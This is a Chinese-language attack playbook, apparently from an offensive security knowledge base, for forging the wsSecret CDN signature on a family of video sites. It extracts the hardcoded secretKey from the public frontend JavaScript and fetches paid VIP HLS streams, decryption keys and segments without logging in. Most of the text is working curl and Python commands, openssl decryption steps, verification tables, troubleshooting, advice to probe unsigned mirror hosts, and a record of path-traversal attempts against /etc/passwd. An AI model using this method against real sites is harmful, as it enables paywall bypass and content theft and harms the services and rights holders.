# maomi 系视频 CDN 防盗链 wsSecret 离线伪造 → 未认证拉 VIP 付费 HLS 流

> 归类：auth-bypass（访问控制/签名校验依赖客户端可读密钥）
> 适用：maomi 系影视/视频站群的**媒体 CDN**（Cloudflare Worker 回源 S3 兼容桶），前端 SPA 里有 `secretKey` 常量
> 关联：kb#721 是同一站群的 `/api` 加密信封（配置/内容库只读）；本条是其**下游媒体面**——用同一条 vi​​p_list 里拿到的路径继续拉流

## 0. 一句话原理

媒体 CDN 的防盗链只做一件事：

```
wsSecret = MD5(secretKey + <URI> + wsTime)
```

而 `secretKey` 被硬编码在公网可下载的前端 `main.js` 里（`this.secretKey="..."`，与 `addVidKeyParam2()` 生成
`?wsSecret=<md5>&wsTime=<ts>` 的逻辑相邻）。于是签名不是边界，只是一个「可离线重算的函数」：
任何人可为**任意**媒体路径生成合法 `wsSecret`，无需账号、Cookie、订阅态。

## 1. 前置条件

- 能匿名下载目标前端包：`https://<STATIC_HOST>/build1/static/js/main.<hash>.js`（hash 会变，用正则匹配 `main.*.js`）。
- 已知媒体路径（URI）。最省事的来源是同一个站群未认证的 `POST /api/index/home`：解密信封后
  `vip_list[].video_url` 直接给出 `/common/impulses/.../hls/N/index.m3u8`；`config.topic_is_free="0"` 可佐证属付费区。
  （信封构造见 kb#721。）
- 请求需带浏览器/iPhone UA 与该站点域名的 Referer（部分 Worker 会对裸 UA/无 Referer 直接 403，容易误判成"签名不对"）。
- 本机若有系统代理，注意 `--noproxy '*'` / `trust_env=False`，否则可能落到 CDN 首页 HTML。

## 2. 取密钥并验形态

```bash
JS=$(curl -sS --noproxy '*' "https://<STATIC_HOST>/build1/static/js/main.<hash>.js")
echo "$JS" | grep -oE 'secretKey="[^"]+"'          # → secretKey="<32位>"
echo "$JS" | grep -oE 'addVidKeyParam2' | head -1  # 确认生成逻辑在此处
```

密钥形态：32 字符 ASCII，**直接当字符串**拼（不做 base64 解码、不做 hex）。换部署会变，必须每次现取。

## 3. 签名与请求

```bash
URI='/common/impulses/impulses//<id>__<n>/hls/1/index.m3u8'   # 注意路径里的双斜杠要保留
WS_TIME=$(( $(date +%s) + 300 ))                              # 服务端接受 now+300
WS_SECRET=$(python3 -c "
import hashlib,sys
key='<32位 secretKey>'
print(hashlib.md5((key+sys.argv[1]+sys.argv[2]).encode()).hexdigest())
" "$URI" "$WS_TIME")

curl -sS --compressed -A "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148" \
     -e "https://<SITE>/" \
     "https://<MEDIA_HOST>${URI}?wsSecret=${WS_SECRET}&wsTime=${WS_TIME}" -o idx.m3u8 -D idx.hdr
```

`idx.m3u8` 应含：

```
#EXTM3U
#EXT-X-KEY:METHOD=AES-128,URI=".../enc.key?wsSecret=...&wsTime=..."
#EXTINF:1.001,
.../index0.ts?wsSecret=...
```

## 4. 取解密密钥与分片（完整播放链）

对 `enc.key`、`index0.ts` 用**同一公式、各自 URI** 重新签一次（清单里的 wsSecret 是给清单路径算的，不能直接复用）：

```bash
for P in "${URI%index.m3u8}enc.key" "${URI%index.m3u8}index0.ts"; do
  T=$(( $(date +%s) + 300 ))
  S=$(python3 -c "import hashlib,sys;print(hashlib.md5(('<KEY>'+sys.argv[1]+sys.argv[2]).encode()).hexdigest())" "$P" "$T")
  curl -sS -A "<iPhone UA>" -e "https://<SITE>/" "https://<MEDIA_HOST>${P}?wsSecret=${S}&wsTime=${T}" -o "$(basename "$P")"
done
```

实测回显（同类目标）：

| 对象 | 状态 | 大小/类型 |
|---|---|---|
| `index.m3u8`（伪造签名） | 200 | 39588B, `application/vnd.apple.mpegurl`（gzip） |
| `enc.key` | 200 | 16B, `application/octet-stream` |
| `index0.ts` | 200 | 225232B, `video/mp2t` |

拿 `enc.key` 即可 `openssl enc -d -aes-128-cbc -K <hex> -iv <hex> -in index0.ts` 本地解密（IV 一般取分片前 16 字节或清单声明值，按实际实现）。HTTP 头里可见 `x-worker-*` / `x-debug-host: cfworker-*`，可确认是 Cloudflare Worker 在跑这层签名校验。

## 5. 三态对照（判据，务必做）

同一个 URI、同一 UA / Referer，只改查询串：

| 组 | 请求 | 预期 |
|---|---|---|
| 阴性基线 | 无 `wsSecret`/`wsTime` | 403 `text/html`（~2KB 错误页） |
| 阴性对照 | `wsSecret=000…0&wsTime=<任意>` | 403 |
| 阳性 | 离线算出的 `wsSecret` + `wsTime` | 200 `application/vnd.apple.mpegurl`，`#EXTM3U` |

只有「403 → 403 → 200」三态成立，才能断定是**签名可离线伪造**，而不是源站根本没校验（那样第一组就该 200）或 UA/Referer 被拦。

## 6. 影响判定（为什么算绕过付费墙）

必须证明该路径属于付费区，否则只是"公开视频能播"：

1. 从 `POST /api/index/home`（未认证）解出的 `vip_list[i]` 里取 `video_url` —— 字段名即 VIP 列表；
2. 同响应 `config.topic_is_free="0"`；
3. 应用侧对该 id 的详情页/播放接口要求登录或 VIP（返回 code 2000 之类）。

三条任一缺失就降级描述为"媒体域签名可伪造"，不要直接写"付费视频泄露"。

## 7. 旁路：镜像/下载域常常完全免签

`vip_list[].down_url` 常指向另一台独立分发主机（不同于 Worker 媒体域）。实测该类主机对**同 file_name** 的对象
连签名都不校验：`curl -r 0-1023` 直取 → `206 video/mp4`。
⇒ 横向时优先把 `down_url` / `static_host` / `img_host` 里的域名都试一遍，出现"免签镜像"即无需逆向前端。

## 8. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 一直 403 且错误页是 HTML | ① 没带 UA/Referer；② URI 与请求行不一致（双斜杠、URL 编码 `%2F`、大小写）；③ 用的是清单的 wsSecret 去请求分片 |
| 403 但错误页只有几十字节 | 命中 Worker 的 UA 规则（curl 默认 UA），换浏览器/iPhone UA |
| 403 且 header 含 `x-debug-host` | 说明确实到了签名校验层，检查 MD5 输入顺序（key+URI+time，**无分隔符**）与 wsTime 是否过期 |
| 200 但正文是站点首页 HTML | 本机系统代理劫持 → `--noproxy '*'` / `trust_env=False` |
| 200 但清单里分片全 403 | 分片需独立签名；把 `#EXT-X-KEY` / `#EXTINF` 后的相对路径按同样公式重签 |
| enc.key 16B 但解密失败 | IV 取法不对（有的实现 IV=0，有的取分片前 16B），看清单 `#EXT-X-KEY` 是否带 `IV=` |

## 9. 边界 / 已证否

- 这层签名**只保护媒体对象**，不是存储桶的鉴权：`/common/../index.php`、`../../../../etc/passwd`、`%2e` 编码变体、
  根路径全部 403，未见目录列举或读桶内其它对象 → 别把它当成 LFI/桶遍历来用。
- 签名里没有用户身份分量，所以伪造不区分 VIP/普通用户；但也不会因此拿到用户数据。
- 只读：本面没有上传/写入语义。进一步拿命令执行仍需另找入口（上传/反序列化/管理面）。

## 10. 脱敏

`secretKey` 是**目标前端公开 JS 中的协议常量**（非用户凭据），保留原文以便在同站群复用；主机名统一以
`<MEDIA_HOST>` / `<STATIC_HOST>` / `<SITE>` 表示，媒体 id 保留原形。真实客户域名、下游镜像域名不写入正文。
